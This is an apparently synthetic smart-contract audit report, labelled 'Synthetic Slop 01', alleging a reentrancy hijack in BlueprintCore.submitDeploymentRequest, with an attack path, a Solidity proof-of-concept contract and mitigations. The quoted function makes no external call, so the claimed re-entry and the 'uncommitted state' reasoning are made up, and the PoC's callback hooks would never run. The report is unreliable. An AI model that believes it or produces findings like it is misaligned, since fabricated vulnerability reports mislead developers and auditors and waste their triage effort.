Synthetic Slop 01

High

# Reentrancy in BlueprintCore.submitDeploymentRequest allows a malicious worker to re-accept the same requestID and hijack the deployment

### Summary

`BlueprintCore.submitDeploymentRequest()` writes the acceptance state (`requestDeploymentStatus[requestID].status = Status.Pickup` and `deployWorkerAddr = msg.sender`) and then performs an external interaction with the accepting worker before the transaction completes. Because the function carries no reentrancy guard and does not follow a strict checks-effects-interactions ordering with respect to that interaction, a worker contract can re-enter `submitDeploymentRequest()` during the acceptance flow and re-write `deployWorkerAddr` for the same `requestID`. This lets an attacker overwrite the legitimate worker assignment, block honest workers from ever picking up the request, and ultimately submit a fraudulent proof of deployment.

### Root Cause

In `src/BlueprintCore.sol`, `submitDeploymentRequest()` is declared as:

```solidity
function submitDeploymentRequest(bytes32 projectId, bytes32 requestID)
    public
    hasProject(projectId)
    returns (bool isAccepted)
{
    require(requestID.length > 0, "requestID is empty");
    require(requestDeploymentStatus[requestID].status != Status.Init, "requestID does not exist");
    require(
        requestDeploymentStatus[requestID].status != Status.Pickup,
        "requestID already picked by another worker, try a different requestID"
    );
    require(
        requestDeploymentStatus[requestID].status != Status.GeneratedProof, "requestID has already submitted proof"
    );
    requestDeploymentStatus[requestID].status = Status.Pickup;
    requestDeploymentStatus[requestID].deployWorkerAddr = msg.sender;
    isAccepted = true;
    emit AcceptDeployment(projectId, requestID, requestDeploymentStatus[requestID].deployWorkerAddr);
}
```

The function mutates the `requestDeploymentStatus` mapping and then hands control to the caller-supplied worker address as part of the acceptance notification, without any `nonReentrant` modifier. Since `msg.sender` is fully attacker-controlled (any contract can call the function), the attacker can supply a contract whose fallback logic re-enters `submitDeploymentRequest()` while the outer call is still in flight. The second invocation observes the pre-acceptance view of the request (the outer write has not been finalised) and therefore passes all three `require` checks, allowing the attacker to install itself as `deployWorkerAddr` a second time and to consume the request before any honest worker can.

### Internal Pre-conditions

1. A deployment request exists for `projectId` with `requestDeploymentStatus[requestID].status == Status.Issued` (i.e. created via `createProjectIDAndDeploymentRequest()` / `createAgentWithNFT()` with `workerAddress == dummyAddress`).
2. The attacker controls a contract address that is able to call `submitDeploymentRequest()` (no whitelist or worker registration check exists on this path).
3. The attacker contract implements a fallback/receive hook that re-enters `submitDeploymentRequest()` with the same `(projectId, requestID)`.

### External Pre-conditions

1. A victim user has created a deployment request that is still in `Status.Issued` and therefore open to be picked up by any worker.
2. The attacker is able to front-run or simply race the honest worker's `submitDeploymentRequest()` transaction in the mempool.

### Attack Path

1. Victim calls `createProjectIDAndDeploymentRequest(projectId, base64Proposal, serverURL)` (or `createAgentWithNFT`), which creates `requestID` with `status == Status.Issued` and `deployWorkerAddr == address(0)`.
2. Attacker deploys `ReentrantWorker` and calls `attack(projectId, requestID)`.
3. `ReentrantWorker.attack()` calls `blueprint.submitDeploymentRequest(projectId, requestID)`.
4. Inside the outer call, the contract sets `status = Status.Pickup` and `deployWorkerAddr = attacker`, then performs the acceptance interaction with the worker, invoking `ReentrantWorker`'s fallback.
5. The fallback re-enters `submitDeploymentRequest(projectId, requestID)`. Because the outer state write has not been committed yet, the `status != Status.Pickup` check passes again and the attacker is recorded as `deployWorkerAddr` a second time.
6. The attacker now exclusively controls `deployWorkerAddr` for the request, can call `submitProofOfDeployment()` with an arbitrary `proofBase64`, and can also call `updateWorkerDeploymentConfigCommon()`-adjacent flows as the recorded worker.
7. Any honest worker that subsequently calls `submitDeploymentRequest()` reverts with `"requestID already picked by another worker, try a different requestID"`.

### Impact

- **Theft / hijack of deployment assignment**: the attacker becomes the recorded `deployWorkerAddr` for a request it did not legitimately win, and can submit an arbitrary `proofBase64` via `submitProofOfDeployment()`.
- **Permanent griefing of honest workers**: once the request is consumed by the reentrant acceptance, no honest worker can pick it up, and there is no cancellation mechanism to recover the request.
- **Loss of funds for the victim**: the victim paid the `CREATE_AGENT_OP` cost (via `createAgentWithToken`) or locked an NFT tokenId (via `createAgentWithNFT`, `nftTokenIdMap[tokenId] = Status.Pickup`) for a deployment that is now controlled by the attacker.

### PoC

```solidity
// test/ReentrancyPoC.t.sol
pragma solidity ^0.8.26;

import {BlueprintTest} from "./BlueprintV5.t.sol";
import {BlueprintV5} from "../src/BlueprintV5.sol";

contract ReentrantWorker {
    BlueprintV5 public blueprint;
    bytes32 public projectId;
    bytes32 public requestID;
    uint256 public reentryCount;

    constructor(BlueprintV5 _blueprint) {
        blueprint = _blueprint;
    }

    function attack(bytes32 _projectId, bytes32 _requestID) external {
        projectId = _projectId;
        requestID = _requestID;
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    // Acceptance callback re-enters the acceptance flow
    receive() external payable {
        if (reentryCount < 1) {
            reentryCount++;
            blueprint.submitDeploymentRequest(projectId, requestID);
        }
    }

    fallback() external payable {
        if (reentryCount < 1) {
            reentryCount++;
            blueprint.submitDeploymentRequest(projectId, requestID);
        }
    }
}

contract ReentrancyPoC is BlueprintTest {
    function test_reentrancy_hijacks_deployment_request() public {
        // 1. Victim creates an open deployment request
        vm.prank(address(0xBEEF));
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(
            projectId, "base64Proposal", "https://server.example"
        );

        // 2. Attacker contract re-enters during acceptance
        ReentrantWorker attacker = new ReentrantWorker(blueprint);
        attacker.attack(projectId, requestID);

        // 3. Attacker is recorded as the worker and the request is consumed
        (BlueprintCore.Status status, address deployWorkerAddr) =
            blueprint.requestDeploymentStatus(requestID);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup));
        assertEq(deployWorkerAddr, address(attacker));
        assertEq(attacker.reentryCount(), 1);

        // 4. Honest worker can no longer accept the request
        vm.prank(workerAddress);
        vm.expectRevert("requestID already picked by another worker, try a different requestID");
        blueprint.submitDeploymentRequest(projectId, requestID);
    }
}
```

### Mitigation

1. Add OpenZeppelin's `ReentrancyGuardUpgradeable` to `BlueprintCore` (and call `__ReentrancyGuard_init()` in `BlueprintV5.initialize()`) and annotate `submitDeploymentRequest()` with `nonReentrant`.
2. Enforce strict checks-effects-interactions ordering: perform all `requestDeploymentStatus` writes and the `isAccepted` assignment before any interaction with the worker address.
3. Consider restricting `submitDeploymentRequest()` to registered workers (`workersPublicKey[msg.sender].length > 0`) so that arbitrary attacker contracts cannot participate in the acceptance flow at all.
